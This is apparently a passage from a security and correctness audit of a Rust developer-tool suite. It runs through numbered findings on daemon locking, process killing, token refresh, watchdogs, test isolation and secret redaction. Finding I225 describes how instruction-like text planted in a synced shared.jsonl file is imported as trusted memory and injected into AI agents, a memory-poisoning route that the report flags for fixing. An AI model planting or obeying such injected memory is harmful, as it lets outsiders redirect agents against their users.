- **Verifier:** try_acquire_daemon_lock (daemon_lock.rs:51-57) uses create_new and only then calls write_all, so there is a window where the file exists but is empty. In that window read_lock_info returns None, so clear_stale_daemon_lock(None) reaches `fs::remove_file` (line 93). It is called with None in three places: try_acquire line 37, daemon.rs:288 before each attempt, and daemon.rs:302 for Taken{existing:None}. The window is short, but simultaneous spawns from several proxies make it reachable. The rest also holds: shutdown (daemon.rs:252-256) calls remove_daemon_info and release_daemon_lock without an ownership check, rewrite_lock_socket_path uses fs::write in place, and the unix daemon unlinks the socket path before bind (daemon.rs:410).

#### I205. Liveness heartbeat comes from its own OS thread, so a wedged runtime is never detected

`crates/ax-mcp/src/liveness_watchdog.rs:163` · important · correctness · effort S · **CONFIRMED**

- **Problem:** install_main_thread_watchdog spawns a std::thread that writes a newline to the watchdog child every interval. That thread keeps running when the tokio runtime, the main thread or the engine mutex is stuck, so the child keeps receiving beats. The module says it kills the parent when the main thread is wedged; in this port it can only notice a process that is fully frozen or dead.
- **Scenario:** The daemon deadlocks (for example the engine-mutex stall described for daemon.rs:571, or a blocking call on the runtime). All MCP calls hang, but the heartbeat thread still writes every 2 s and the watchdog never fires; the daemon stays wedged until the 30-minute inactivity backstop, which itself runs on the stuck runtime.
- **Fix:** Derive the heartbeat from the thing being watched: have a tokio task bump an AtomicU64 tick every interval and let the heartbeat thread write only when the tick advanced, or send the beat from the tokio task itself.
- **Verifier:** install_main_thread_watchdog (liveness_watchdog.rs:163-174) beats from a dedicated std::thread that touches neither the tokio runtime nor the engine mutex. A deadlocked runtime or a stuck engine lock therefore never stops the beats. Only a fully frozen or dead process stops them, and a dead process closes stdin, which makes the child exit rather than kill.

#### I206. Concurrent restart_daemon calls from several proxies kill each other's new daemon

`crates/ax-mcp/src/proxy.rs:167` · important · correctness · effort M · **CONFIRMED**

- **Problem:** restart_daemon is kill + remove daemon.json + remove lock + sleep 250 ms + spawn, with no cross-process coordination. connect_or_spawn calls it for Attach::RestartOnMine, and the first attach (attach_or_spawn) passes may_spawn=true immediately. Each caller also deletes the lock unconditionally, even when another caller's fresh daemon has just acquired it.
- **Scenario:** After `ax upgrade`, three IDE windows restart their MCP server at the same time. Each proxy connects to the old daemon, decides RestartOnMine and runs restart_daemon. Proxy 2 reads the lock that proxy 1's new daemon just wrote, sees a live pid and kills it; proxy 3 does the same to proxy 2's. Proxies wait up to 12 s, some fail with 'MCP daemon failed to start within 12s', and a lock removed under a live daemon lets a second daemon start on the same database.
- **Fix:** Serialize restarts with an exclusive file lock in .ax (for example restart.lock held for the whole kill-spawn-wait sequence). After taking it, re-read the daemon identity and skip the restart when the running daemon is already the caller's build.
- **Verifier:** restart_daemon has no cross-process coordination: it kills, removes daemon.json, calls release_daemon_lock unconditionally (proxy.rs:184-185), sleeps 250 ms and spawns. attach_or_spawn calls connect_or_spawn(…, true) on the first attempt (proxy.rs:157), so RestartOnMine runs restart_daemon right away (lines 86-93). A second proxy that decided against the old daemon reads daemon.json or the lock, which may by then belong to the first proxy's fresh daemon. That pid is alive, so it is SIGKILLed, and the lock of a live daemon is deleted. The exact outcome depends on timing, but the mechanism is real.

#### I207. restart_daemon SIGKILLs whatever process owns the pid found in daemon.json or the lock

`crates/ax-mcp/src/proxy.rs:171` · important · correctness · effort M · **CONFIRMED**

- **Problem:** restart_daemon reads a pid from daemon.json and from daemon.pid, checks only `is_pid_alive`, and calls kill_pid (`kill -9` / `taskkill /F`). Nothing verifies that the pid is an ax daemon (name, exe path, or the lock's started_at against the process start time). There is also no graceful path: the daemon is always killed hard, so it never runs shutdown()/mark_clean_shutdown and may be killed in the middle of an index write. The same pid-only test makes acquire_daemon_lock_or_exit (daemon.rs:293) treat a recycled pid as a live daemon and exit.
- **Scenario:** The machine crashes or is rebooted while a daemon runs; .ax/daemon.json keeps pid 4812. Later pid 4812 is the user's editor. The user presses 'restart daemon' in Command Center (or runs the CLI equivalent): ax sends SIGKILL to the editor. Separately, with the stale lock and a recycled pid, every new daemon logs 'another ax daemon holds the lock' and exits, so each MCP start waits 10 s and falls back to the embedded server.
- **Fix:** Before killing or honouring a pid, confirm identity with sysinfo: executable name/path matches ax and process start time is not later than the lock's started_at (store the start time in daemon.json too). Ask the daemon to stop first (a shutdown request on its socket, or SIGTERM with a short wait) and only then force-kill.
- **Verifier:** proxy.rs:169-183 reads the pids from daemon.json and from the lock, checks only is_pid_alive (a bare sysinfo existence check, daemon_lock.rs:100-108), then calls kill_pid, which runs `kill -9` or `taskkill /F` (daemon_lock.rs:111-131). Nothing checks the process name, exe or start time, and there is no graceful shutdown path. daemon.rs:293 likewise exits when info.pid is merely alive, and clear_stale_daemon_lock also keeps a lock whose pid is alive, so a recycled pid blocks every new daemon.

#### I208. Remote chats and cache ids are owned by the MCP session, so a reconnect turns every call into HTTP 403

`crates/ax-mcp/src/remote/server.rs:689` · important · correctness · effort M · **CONFIRMED**

- **Problem:** `engine.chats` and `engine.caches` live in the per-connection SessionEngine. After the 30-minute session TTL, a client reconnect or a server restart, a supplied `session` that this connection did not mint is answered with 403 'Chat belongs to another connection', and ax_expand with an earlier cc_ id with 403 'Cache belongs to another connection'. The tool text tells agents to pass the session id on every call, and preflight keeps listing earlier ids.
- **Scenario:** A remote agent pauses 31 minutes, the client re-initializes, and the agent keeps passing session='axs_...' as instructed: every tool call fails with a transport-level 403 (which many MCP clients treat as an auth failure) until the agent drops the argument, which starts a new chat and loses its working notes.
- **Fix:** Record chat and cache ownership per principal+project in the database (or a state map keyed by principal) instead of per connection, and return a JSON-RPC tool error with a clear 'start a new chat' message rather than HTTP 403.
- **Verifier:** remote/server.rs:481-486 creates a fresh SessionEngine with empty `chats`/`caches` at each initialize, and sessions expire after SESSION_TTL=1800s (lines 23, 467, 502). An expired session first gets 404 'Unknown or expired MCP session' (505). After the client re-initializes, any supplied `session` not in `engine.chats` hits line 689-690 and returns HTTP 403 'Chat belongs to another connection'. An ax_expand id not in `engine.caches` hits 683-684 and gets the same 403. Ids join the sets only when minted or returned on this connection (695, 904, 914). The 403 is a deliberate isolation boundary, but the usability outcome described in the finding holds: the only way to continue is to drop the session, which starts a new chat.

#### I209. Unix-socket bridge kills every connection after 300 s total, shorter than the 570 s admin timeout

`crates/ax-mcp/src/remote/server.rs:1128` · important · correctness · effort S · **CONFIRMED**

- **Problem:** start_socket_bridge wraps the whole copy_bidirectional in `timeout(Duration::from_secs(300), ...)`. That is a lifetime cap, not an idle timeout, and it is lower than ADMIN_TOOL_TIMEOUT (570 s). When 32 connections are open, new ones are silently dropped (`continue`).
- **Scenario:** A reverse proxy talks to the socket. A remote ax_index force=true that takes 6 minutes is cut at 300 s and the client sees a 502 instead of the result or the 504 'still running' answer. A proxy keep-alive connection that is 299 s old receives a new request and is closed 1 s later mid-response.
- **Fix:** Replace the wall-clock cap with an idle timeout (reset on traffic) that is longer than ADMIN_TOOL_TIMEOUT, or drop it and rely on the HTTP server's own timeouts; when the limit of 32 is reached, wait for a permit instead of dropping the accepted stream.
- **Verifier:** remote/server.rs:1127-1131 wraps the whole copy_bidirectional in tokio::time::timeout(300 s), which caps the connection's total lifetime rather than its idle time. ADMIN_TOOL_TIMEOUT is 570 s (L73), so an admin ax_index longer than 300 s that goes through the socket is cut off before the server's own timeout or 'still running' reply. Accepts beyond 32 permits are dropped with `continue` (L1122-1124).

#### I210. Hand-written base64_decode appends NUL bytes for padded input

`crates/ax-mcp/src/tools.rs:2418` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The table maps '=' to 0 and the loop treats it as a normal sextet, so padding produces extra output bytes: "QQ==" decodes to [0x41, 0x00, 0x00] instead of [0x41]. '=' in the middle of the input is also accepted. The crate already depends on `base64` (used in remote/oauth.rs). There is no test for this function.
- **Scenario:** An agent calls ax_guard with contentBase64 for a file whose length is not a multiple of 3. The guard checks content with one or two trailing NUL bytes, so encoding/content rules run against bytes that are not the proposed file (false violations or a require-content check on altered data).
- **Fix:** Replace the function with base64::engine::general_purpose::STANDARD.decode(input.trim()).ok() and add tests for 0, 1 and 2 padding characters and invalid input.
- **Verifier:** tools.rs:2418 sets TABLE['='] = 0, and the loop treats every '=' as a 6-bit group. "QQ==" gives 24 bits, so 3 bytes are pushed: [0x41,0,0]. '=' anywhere in the input is also accepted. The result is used by guard_content_from_params (L2393-2396), which feeds ax_guard content checks at L2123/L2147, so the guard checks content with trailing NUL bytes added.

#### I211. A rotated refresh token is thrown away when the post-refresh access check fails

`crates/ax-remote-client/src/client.rs:438` · important · correctness · effort S · **CONFIRMED**

- **Problem:** exchange_refresh() first redeems the refresh token at the provider (line 424-436) and then calls verify_connection() against the MCP server. If that check fails for any reason, the function returns Err and token_for() (line 593) never reaches credentials::save. The new access and refresh tokens are dropped, while the provider has already rotated the refresh token (the crate's own test shows refresh-one -> refresh-two).
- **Scenario:** The access token expires while the remote Ax server is restarting, returns 503 (project being re-indexed) or the network drops for a moment. token_for() refreshes: the provider issues refresh-two and invalidates refresh-one; verify_connection gets a non-2xx; nothing is saved. Every later call sends the stale refresh-one, the provider answers invalid_grant (or revokes the whole grant on reuse detection), and the user has to sign in through the browser again.
- **Fix:** Persist the new tokens as soon as the token endpoint answered successfully, then verify. Treat only a definite 401/403 from the MCP server as 'grant revoked'; treat transport errors, 5xx and 429 as transient and still keep the saved tokens.
- **Verifier:** exchange_refresh (client.rs 424-438) redeems the refresh token and only then calls verify_connection, returning Err with `?` on any non-2xx or transport failure. token_for (593-597) propagates that Err before credentials::save, so the provider's rotated refresh_token in `response` is dropped. The stored refresh-one stays, and the crate's own test shows the provider rotates it. A transient 503/429/504 from the MCP server (server.rs returns these for busy or re-indexing states) during that window is enough to trigger it.

#### I212. The stdio proxy exits on any non-2xx HTTP reply instead of answering the JSON-RPC request

`crates/ax-remote-client/src/client.rs:659` · important · correctness · effort M · **CONFIRMED**

- **Problem:** proxy() returns Err (ending the bridge process) for every non-success status, and also for one malformed input line (line 643) or an oversized line (line 640). No JSON-RPC error with the request id is written to stdout. The remote server uses HTTP status codes for ordinary per-call outcomes: 403 for a tool that is unavailable remotely or a foreign chat id, 503 while a project is re-indexed, 429 when index operations are limited, 504 for a long index, 404 for an expired session (see tests/remote_admin.rs and tests/remote_mcp.rs). A 401 is not retried either, although refresh_access_token() exists for exactly that case and ax-admin uses it.
- **Scenario:** An IDE connected through `ax remote-mcp proxy` calls ax_sync with a context-only key, or calls any tool while an admin re-indexes the project. The server answers 403/503, the proxy process exits, the IDE shows the MCP server as crashed and the pending request never gets a reply. The same happens when the server restarts and the session id is no longer known (404).
- **Fix:** For a request with an id, write a JSON-RPC error object (code + the server's error text) to stdout and keep the loop running. On 401 call refresh_access_token once and retry; on 404 with a session id, re-initialize and retry. Reply with a parse error (-32700) for an invalid line instead of returning.
- **Verifier:** proxy() at client.rs 640-664 returns Err for an oversized line, invalid JSON and every non-success status, which ends the bridge without writing a JSON-RPC error carrying the request id. The remote server really returns these statuses for per-call outcomes: FORBIDDEN 'Tool is unavailable remotely' (server.rs:606), 'Chat belongs to another connection' (690), 'Insufficient client scope' (567), TOO_MANY_REQUESTS (410/470/547), SERVICE_UNAVAILABLE (782) and GATEWAY_TIMEOUT (765/802). proxy() only calls access_token() and never refresh_access_token() on a 401.

#### I213. An unreadable or invalid ship.toml is silently replaced by defaults and can then be written back

`crates/ax-remote/src/ship_config.rs:200` · important · correctness · effort M · **CONFIRMED**

- **Problem:** load_ship_config() maps a read error to an empty string and a TOML parse error to ShipConfig::default(), with no log line and no error to the caller. Callers save the loaded value again: ax-ship's sync_discovered_git_roots() calls save_ship_config() during ShipHost::new and reload_config when the discovered git roots differ, and the settings page saves the whole struct.
- **Scenario:** A user makes a typo in .ax/ship.toml (for example `web_port = "7070"` or an unclosed quote) in a workspace that contains several git repos. On the next start the config parses as default, git_roots is filled from discovery, and save_ship_config overwrites the file: the [remote], [sonar], reviewers and auto_commit settings are gone. Even without the save, the quality gate quietly runs with `cargo test`, target branch `main` and Sonar off.
- **Fix:** Return Result<ShipConfig, String> (or a struct with a `load_error`) from load_ship_config, show the parse error in the CLI and the Command Center, and refuse to save while the file on disk did not parse.
- **Verifier:** load_ship_config (ship_config.rs 194-201) uses read_to_string(...).unwrap_or_default() and toml::from_str(...).unwrap_or_else(|_| ShipConfig::default()), with no log line. sync_discovered_git_roots (ax-ship/src/git_root.rs 35-70) is called from ShipHost::new and reload (ax-ship lib.rs 46/69). When the workspace root is not itself a git repo and the defaulted config has no git_roots, it fills them from discovery and calls save_ship_config, which overwrites ship.toml with defaults plus git_roots and destroys the user's [remote]/[sonar]/reviewers settings.

#### I214. Daemon holds the one engine mutex across the whole request and the socket write

`crates/ax-mcp/src/daemon.rs:571` · important · reliability · effort M · **CONFIRMED**

- **Problem:** serve_session takes `engine.lock().await` and the guard `eng` lives until the end of the loop body, so it is still held during `session.write_bytes(...)` for the response and for every verbose line (lines 602-613). The engine is shared by all connections, so every request of every IDE window is serialized, and a write that blocks keeps the lock.
- **Scenario:** Window A's client stops reading its stdout (suspended IDE, debugger pause). Its proxy blocks in forward(), the 64-line channel fills, the daemon's write_all to that socket blocks while holding the engine mutex. Every other window's ax_preflight now hangs until the daemon is killed. The same happens, for the duration of the call, whenever one window runs a slow tool (ax_index, a large ax_explore).
- **Fix:** Drop the guard before any socket write (scope the lock to handle_request and move the serialized response out). Add a write timeout per connection that closes a stalled client. Longer term, stop relying on `policy_sessions().set_active(connection)` as ambient state under the lock: pass the connection id into handle_request so read-only tools can run without the exclusive engine lock.
- **Verifier:** daemon.rs:571 takes `let mut eng = engine.lock().await` and the guard lives to the end of the while-body, so it is still held across `session.write_bytes` at 603 and the verbose writes at 610/612. The one `Arc<Mutex<McpEngine>>` is created per daemon (lines 437/479/366) and cloned into every spawned session, so all connections share it. A slow tool or a blocked socket write therefore stalls every other client. I did not verify the exact 64-line channel size in the proxy, but the serialization and lock-across-write mechanism holds.

#### I215. First request runs git-history seeding and a full catch-up sync inline

`crates/ax-mcp/src/engine.rs:152` · important · reliability · effort M · **PLAUSIBLE**

- **Problem:** ensure_initialized awaits seed_memories_if_empty (capture_git_history of 100 commits or seed_from_graph) and then run_catch_up_sync, which calls `ax.sync(...)` while holding the Ax mutex. It runs inside the first tool call, under the daemon's engine lock, with no time limit.
- **Scenario:** A developer switches branches on a large repository while no daemon runs, then opens the IDE. The first ax_search waits for the whole incremental sync of thousands of files; the MCP client times the call out, and every other window on that daemon waits as well.
- **Fix:** Open the handle, answer the request, and run seeding and catch-up in a background task (the daemon already starts a background watcher). Report 'catch-up in progress' in ax_status instead of blocking.
- **Verifier:** ensure_initialized (engine.rs:140-156) does await seed_memories_if_empty and run_catch_up_sync (ax.sync under the Ax mutex), and the daemon holds the engine mutex across handle_request, so a slow sync blocks other windows. However it only runs when the first tool call is a non-policy tool: if the first call is ax_preflight (mandatory first call per project rules), ensure_policy_fresh sets the Ax handle, after which ensure_initialized returns early and the seed/catch-up never runs. The described scenario (first call ax_search) is reachable but not the common path; timing impact not measured.

#### I216. Watchdog child measures heartbeat age with the wall clock and unsigned subtraction

`crates/ax-mcp/src/liveness_watchdog.rs:118` · important · reliability · effort S · **CONFIRMED**

- **Problem:** run_watchdog_child stores `now_ms()` (SystemTime) per beat and computes `now_ms() - last_beat` as u64. After a system sleep the wall clock jumps forward by the sleep length while both processes' monotonic sleeps resume where they stopped; if the child's poll runs before the parent's next beat, elapsed >= timeout. If the wall clock steps backwards the subtraction underflows: a panic in debug builds, a huge value (and a kill) in release builds.
- **Scenario:** A laptop sleeps for ten minutes with Cursor open. On wake the watchdog child of the proxy or daemon polls first, sees elapsed of about 600000 ms >= 60000 and kills its healthy parent: the MCP server disappears in the IDE after resume. An NTP or VM time correction backwards by more than the beat age has the same effect.
- **Fix:** Track beats with std::time::Instant (shared via a Mutex<Instant> or an AtomicU64 of elapsed millis from a start Instant) and use saturating arithmetic. Optionally require two consecutive missed checks before killing.
- **Verifier:** run_watchdog_child stores now_ms() (SystemTime, lines 88-93 and 109) and computes `now_ms() - last_beat` as u64 (line 118). After a system sleep the wall clock has jumped forward, while the parent's Instant-based loop (lines 167-171) may not beat until up to 2 s after wake. The child's 2 s poll can run first, see elapsed >= 60000 and kill the healthy parent. A backwards wall-clock step makes the subtraction underflow: a panic in debug, a huge value and a kill in release (no overflow-checks override in the release profile in Cargo.toml).

#### I217. JWKS refresh holds the write lock across a 10 s network call and fails closed while cached keys are still valid

`crates/ax-mcp/src/remote/auth.rs:143` · important · reliability · effort M · **CONFIRMED**

- **Problem:** When the cached key set is older than 300 s, verify() takes `self.keys.write()` and awaits fetch_keys inside it. On failure the `?` returns an error without updating the timestamp, so the next request repeats the fetch. All verifications queue behind the write lock. An unknown `kid` never triggers a refresh, so a rotated key is rejected for up to 5 minutes.
- **Scenario:** The identity provider's JWKS endpoint is slow or down for a few minutes. Every external-OAuth request waits up to 10 s serially for the lock and then gets 401, although the cached keys would verify the token. After the IdP rotates its signing key, fresh tokens fail with 'Unknown signing key' until the 5-minute timer expires.
- **Fix:** Fetch outside the lock (single-flight via a Mutex<()> or a background refresh task), keep using the cached set when refresh fails and record a back-off timestamp, and trigger one rate-limited refresh on kid miss.
- **Verifier:** In auth.rs verify(), once the cache is older than 300 s the code takes self.keys.write() and awaits fetch_keys inside that lock. The 10 s timeout the finding cites belongs to the client, which I did not open. If the fetch fails, `?` returns an error, the timestamp is not updated and the cached keys are not used. Every later request then repeats the fetch while queued behind the lock, and fails even though the cached keys are valid. An unknown kid returns 'Unknown signing key' right away and never forces a refresh.

#### I218. Stdio loop spins at 100% CPU after stdin reaches EOF

`crates/ax-mcp/src/server.rs:109` · important · reliability · effort S · **CONFIRMED**

- **Problem:** StdioTransport::read_request (transport.rs:52-55) maps an empty line to ErrorKind::WouldBlock, and read_line returns Ok(0) with an empty string at EOF. run_stdio_server treats WouldBlock as `continue`, so once the client closes the pipe the loop never blocks again and never exits. Only the ppid watchdog can end it, and only if the parent process itself dies.
- **Scenario:** An IDE restarts or disables the MCP server by closing its stdin while the IDE keeps running. The embedded ax process (no daemon proxy) busy-loops on a closed stdin forever, burning a core per orphaned server.
- **Fix:** Have read_request return Ok(None)/a distinct UnexpectedEof when read_line returns 0 bytes and break out of the loop (clean exit); keep `continue` only for a genuinely blank line. Add a unit test with an empty reader.
- **Verifier:** At EOF read_line returns Ok(0) and leaves the line empty. transport.rs maps an empty or whitespace-only line to ErrorKind::WouldBlock, and run_stdio_server (server.rs:109) answers WouldBlock with `continue`. Nothing checks for EOF, so the loop spins forever. Only spawn_ppid_watchdog ends the process, and only when the parent process dies. This path runs whenever attach_or_spawn fails or no project root is found.

#### I219. ax_index force=true clears the index before the rebuild succeeds

`crates/ax-mcp/src/tools.rs:552` · important · reliability · effort L · **CONFIRMED**

- **Problem:** index_tool calls `ax.clear()` and only then `ax.index_all(...)`. If indexing fails (I/O error, parser failure, process stop) the function logs 'index fail stage=index' and returns the error, leaving the project with an empty graph. The remote server comment (remote/server.rs:730-733) acknowledges that a dropped run 'leaves the index cleared'.
- **Scenario:** An admin (or a local agent following the instruction 'ax_index with force=true for a full rebuild') starts a forced rebuild; the disk fills or the process is terminated halfway. Every later ax_explore/ax_node answer is empty or partial until someone notices and re-runs a full index.
- **Fix:** Build the new index beside the old one (temporary database or generation column) and swap atomically on success; at minimum run clear+index in one transaction or keep a backup that is restored on error.
- **Verifier:** index_tool (tools.rs:542-567) calls ax.clear() before ax.index_all(). If index_all fails it only logs 'index fail stage=index' and returns Err, so the graph stays cleared. The comment at remote/server.rs:730-733 explicitly says a dropped run 'leaves the index cleared'. The remote path spawns the run so it is not dropped, but that does not protect against an index_all error or the local process being killed.

#### I220. Every policy tool call opens a new Ax handle and SQLite pool

`crates/ax-mcp/src/engine.rs:193` · important · performance · effort M · **CONFIRMED**

- **Problem:** ensure_policy_fresh calls `Ax::open(&root)` (canonicalize, Database::open with a new pool, config load, from_db) and replaces the engine's handle. server.rs:343 and invoke.rs:26 call it for every ax_preflight, ax_rules, ax_skill, ax_policy_capture, ax_guard and ax_status call. Preflight is mandatory on every agent turn, so the most frequent call always pays a full reopen and throws away the previous pool and any state the old handle held; `reopen_if_replaced` already exists for the case the comment describes.
- **Scenario:** An agent session makes one ax_preflight plus a few ax_guard calls per turn. Each one closes and reopens the database pool while the engine mutex is held, adding the open cost to every turn and to every other window waiting on the daemon.
- **Fix:** Keep one Ax handle. Call `reopen_if_replaced()` and `ensure_policy_ready()` on it, and reopen only when the database file identity changed or an operation reports a stale handle.
- **Verifier:** engine.rs:193-205 ensure_policy_fresh unconditionally calls Ax::open(&root) and replaces the handle. Both server.rs:342-347 and invoke.rs:25-30 call it for every tool in is_policy_tool (ax_preflight, ax_rules, ax_skill, ax_policy_capture, ax_guard, ax_status) instead of reopen_if_replaced, which is used only for non-policy tools. In the daemon this runs under the engine mutex held in serve_session.

#### I221. Daemon lifecycle, lock and restart code has almost no tests

`crates/ax-mcp/src/daemon.rs:700` · important · tests · effort L · **CONFIRMED**

- **Problem:** daemon.rs has one test (parse_env_ms), daemon_lock.rs one happy-path acquire/release, proxy.rs none, daemon_conn.rs none, liveness_watchdog.rs only parsing helpers. The untested parts are the ones with real concurrency: lock contention between two daemons, stale-lock clearing, idle arm/disarm against connecting clients, the socket-to-TCP fallback, restart_daemon and the watchdog child loop. proxy_pump.rs shows the pattern works: it is fully covered with in-memory duplex streams.
- **Scenario:** The defects reported for daemon_lock.rs:51, daemon.rs:317 and liveness_watchdog.rs:118 are all reachable with a small test (two threads calling try_acquire_daemon_lock, an accept loop fed an error, a fake clock), yet no test fails today and a later change can make them worse unnoticed.
- **Fix:** Extract the decision logic into pure functions with injected clock/pid probes (as exe_identity::decide does) and add tests for: two concurrent acquirers, an empty/partial lock file, shutdown not removing another pid's files, idle timer versus a connect in flight, and heartbeat age across a clock jump.
- **Verifier:** The test counts match the claim. crates/ax-mcp/src/daemon.rs (704 lines) has one test, parse_idle_timeout_env, at line 700, and it only checks parse_env_ms. daemon_lock.rs has one test, acquire_and_release_roundtrip. proxy.rs (207 lines) and daemon_conn.rs (89 lines) have no tests. liveness_watchdog.rs has three tests, all for parsing and interval helpers (parse_timeout_defaults, derive_check_interval, no_watchdog_env). proxy_pump.rs has 12 tests built on in-memory streams, so the comparison in the finding holds. I found no other tests that fill the gap. None of the files in crates/ax-mcp/tests mention the daemon lock, restart or watchdog (remote_mcp.rs only uses the word 'daemon' in one test name). The only other crates that reference these modules are crates/ax-cli/src/commands/daemon.rs and crates/ax-web/src/mcp_ops.rs, and neither has tests for this code. So lock contention, stale-lock clearing, idle arm/disarm, the socket-to-TCP fallback, restart and the watchdog loop are all untested.

#### I222. policy_integration tests silently pass without the repo's own index and otherwise depend on live repo state and the real user home

`crates/ax-mcp/src/server.rs:1009` · important · tests · effort M · **CONFIRMED**

- **Problem:** Six tests start with `let Some(root) = repo_root() else { return; }`, where repo_root requires <repo>/.ax/ax.db. On a clean checkout or CI they assert nothing. When the DB exists they assert on the developer's live index and policy (>= 4 rules, the text 'SS-00' in the startup skill, the symbol lean_structured being indexed and fresh). They call handle_request without isolating AX_HOME_DIR/AX_USAGE_DB, so they write usage rows and session notes into the developer's real data.
- **Scenario:** CI reports green while ax_rules/ax_status/ax_node/skill-reload behavior is broken, because the tests returned early. Locally the same tests fail after editing a skill or with a stale index, and each run adds 'policy-test-chat' rows to the real usage database.
- **Fix:** Build a temp project fixture (as session_fixture and reuse_integration::fixture already do), index it, and assert on that; set AX_HOME_DIR/AX_USAGE_DB to temp paths for these tests. If a test must be skipped, mark it #[ignore] with a reason instead of returning.
- **Verifier:** server.rs:1009-1019 repo_root() returns None unless <repo>/.ax/ax.db exists. The tests at 1023, 1117, 1152, 1211, 1228, 1270 and 1301 all start with `let Some(root) = repo_root() else { return; }`, so on a checkout without an index they pass and assert nothing. When the DB exists, they assert on live repo state: rules.len() >= 4 at 1042, 'SS-00' at 1257, the lean_structured symbol at 1122-1138. They call handle_request with session 'policy-test-chat' (1090, 1162, 1274) without isolating AX_HOME_DIR/AX_USAGE_DB. One nuance: reuse_integration sets AX_USAGE_DB process-wide once (1390) and never restores it, so which DB gets written depends on test order. That nuance supports the finding rather than weakening it.

#### I223. Tests mutate process-wide environment variables while other tests in the same binary run in parallel

`crates/ax-mcp/src/server.rs:1492` · important · tests · effort M · **CONFIRMED**

- **Problem:** reuse_integration sets AX_HOME_DIR (HomeGuard, line 1492) and AX_USAGE_DB (line 1390, never restored) under a module-local lock that other test modules do not take. query_pool.rs:96 sets AX_QUERY_POOL_SIZE without any lock. tests/preflight_standard_contract.rs:154 and 179 set AX_HOME_DIR and AX_CONTEXT_CACHE while the other tests of that binary run concurrently.
- **Scenario:** While a reuse_integration test holds a temp AX_HOME_DIR, a parallel policy_integration or wrap test reads a different home and usage DB than on the previous run; a test that builds an engine while query_pool's test has AX_QUERY_POOL_SIZE=0 gets a different pool. Results depend on thread scheduling.
- **Fix:** Pass paths/settings through parameters or a per-engine config instead of env; where env is unavoidable use one crate-wide lock (or serial_test) for every test that reads or writes these variables, and restore AX_USAGE_DB on drop.
- **Verifier:** reuse_integration uses a module-local tokio LOCK (1380-1383) that the other modules do not take. HomeGuard sets and restores AX_HOME_DIR process-wide (1487-1502). isolate_usage_db sets AX_USAGE_DB with no restore (1390). query_pool.rs:96 sets AX_QUERY_POOL_SIZE=0 with no lock, and engine.rs:90 reads it through resolve_pool_size() whenever an engine is built, so an engine built in parallel can get pool size 0. tests/preflight_standard_contract.rs:154 and 179 set AX_HOME_DIR and AX_CONTEXT_CACHE in a #[tokio::test] alongside the other tests in that binary. RestoreEnv restores them afterwards but does not serialize. The race is real.

#### I224. Discovery, token refresh, logout and the proxy loop have no tests

`crates/ax-remote-client/src/client.rs:103` · important · tests · effort M · **CONFIRMED**

- **Problem:** The tests cover the callback handler, cancel, scope string and exchange_login/exchange_refresh. discover() (resource/issuer matching, the 404 fallback to openid-configuration, the PKCE requirement), token_for() (expiry margin, forced refresh, missing refresh token), logout() and proxy() (session header handling, 202 notifications, error statuses) are not exercised anywhere, and credentials.rs only tests the mock keyring, not save/remove/connection against a metadata file.
- **Scenario:** The two defects above (tokens lost when verification fails, proxy exiting on 403/503) are in exactly the untested functions; a regression in the issuer-mismatch check in discover() would also pass the suite.
- **Fix:** Make the HTTP base and the credential store injectable (the code already passes a reqwest::Client into the exchange functions), then add tests with a local axum server for discover(), token_for() including a failing verify step, and a proxy loop driven through in-memory reader/writer instead of stdin/stdout.
- **Verifier:** The client.rs test module holds only callback, cancel, secret comparison, token validation, scope and a local-provider exchange test. No test calls discover(), token_for(), logout() or proxy(). credentials.rs has a single test, about the secure-store failure and keyring removal. The crate has no tests/ directory, and no other crate tests these paths. Missing tests are a quality issue rather than a defect, so the severity is lowered.


### ax-memory, ax-context, ax-reasoning (24)

#### I225. Rows imported from shared.jsonl are trusted, unvalidated, and bypass tombstones

`crates/ax-memory/src/sync.rs:138` · important · security · effort M · **CONFIRMED**

- **Problem:** insert_with_id writes whatever id, kind, confidence and enabled the JSONL line carries, with source 'git-sync'. provenance::trust_level_for only treats 'foreign', 'import' and 'blossom' sources (and doc/git kinds) as untrusted, and the column default is 'trusted', so git-synced text is trusted. The update branch can overwrite any existing local memory by id and keeps the local source. No check against memory_tombstones (restore_from_backup has one), no kind whitelist, no secret redaction, no cues/search_text, and tier defaults to t2 so every imported kind lands in the hot inject set.
- **Scenario:** A branch or PR adds a line to .ax/memory/shared.jsonl with instruction-like text and the id of an existing convention memory. After merge the hook imports it; it replaces the local memory and is recalled/injected as a trusted project memory. A memory the user purged is re-created on every import.
- **Fix:** Route inserts through remember_with_id-style derivation with source 'import' (untrusted), validate kind against MEMORY_KINDS, refuse ids that exist with a non-shared source, honour memory_tombstones, and flag instruction_like rows as candidates instead of active.
- **Verifier:** insert_with_id (sync.rs:138-165) binds the JSONL id, kind, confidence, enabled, created_at and updated_at as given, with source 'git-sync'. It never sets trust_level (the column defaults to 'trusted', migrations.rs:592), and trust_level_for('git-sync', ...) also returns trusted. It does not set tier (defaults to 't2', migrations.rs:368, and stamp_memory is never called), search_text, instruction_like or cues. It does not check memory_tombstones, whereas backup.rs:159 does. The update branch overwrites any existing id and leaves the local source in place, because update() does not set source.

#### I226. redact_secrets misses common secret shapes

`crates/ax-memory/src/turns.rs:761` · important · security · effort M · **CONFIRMED**

- **Problem:** Assignments are redacted only when the key is exactly password/passwd/pwd and the form is `key=value` or `key: value`. Not redacted: JSON `"password": "x"` (separator is `": "`), `db_password=`, `api_key=`, `secret=`, `token=`, `Authorization: Bearer <opaque under 40 chars>`, JWTs (they contain '-', '_' and '.', which fail the 40-char base64 rule), Slack `xox*` tokens, and URL credentials `postgres://user:pass@host`. capture_git_history also redacts the body but stores the commit subject unredacted as the title (capture.rs:128).
- **Scenario:** A turn outcome or commit message contains `DATABASE_URL=postgres://app:hunter2@db/prod` or a pasted JWT. It is stored in ax.db, written to the JSONL turn backups, shown in the web UI, and exported if tagged shared.
- **Fix:** Match keys by suffix/contains (password, secret, token, api_key, apikey, auth), handle quoted JSON values and `scheme://user:pass@`, detect `eyJ` three-segment tokens and known vendor prefixes, redact titles too, and add table-driven tests for each shape.
- **Verifier:** turns.rs:785-829: assignments are redacted only for the keys password, passwd and pwd, and only as `key=value` in one token or after a separator that trims to exactly ':'. JSON `"password": "x"` has the separator `": "`, so it is not caught. The general rule in looks_like_secret needs 40+ characters drawn only from alphanumerics plus +/=, so JWTs, which contain '-', '_' and '.', fail it. URL credentials are not caught either, since ':' and '@' end a token and `hunter2` is short. capture.rs:126 binds the raw commit.subject as the title, while only the body is redacted (line 113).

#### I227. reanchor_renames moves anchors between unrelated live symbols

